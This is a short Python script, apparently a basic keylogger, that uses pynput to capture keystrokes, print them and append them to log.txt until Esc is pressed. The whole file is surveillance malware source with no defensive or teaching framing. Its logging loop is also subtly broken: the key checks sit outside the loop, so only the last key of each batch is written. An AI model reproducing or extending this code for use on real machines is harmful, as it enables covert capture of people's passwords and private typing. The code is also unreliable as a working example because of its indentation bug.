from pynput import keyboard
c = 0
keys = []

def key_press(key):
    print("{0}" .format(key))
    global c, keys
    keys.append(str(key))
    c+=1
    if c>1:
        c=0
        write_file(keys)
        keys = []

def write_file(keys):
    with open("log.txt","a") as f:
        for key in keys:
            k = str(key).replace("'", "")
        if k.find("space") > 0:
            f.write(" ")
        if k.find("enter") > 0:
            f.write("\n")
        elif k.find("Key") == -1:
            f.write(k)

def key_release(key):
    if key == keyboard.Key.esc:
        return False

with keyboard.Listener(
 on_press=key_press,
 on_release=key_release) as listener:
 listener.join()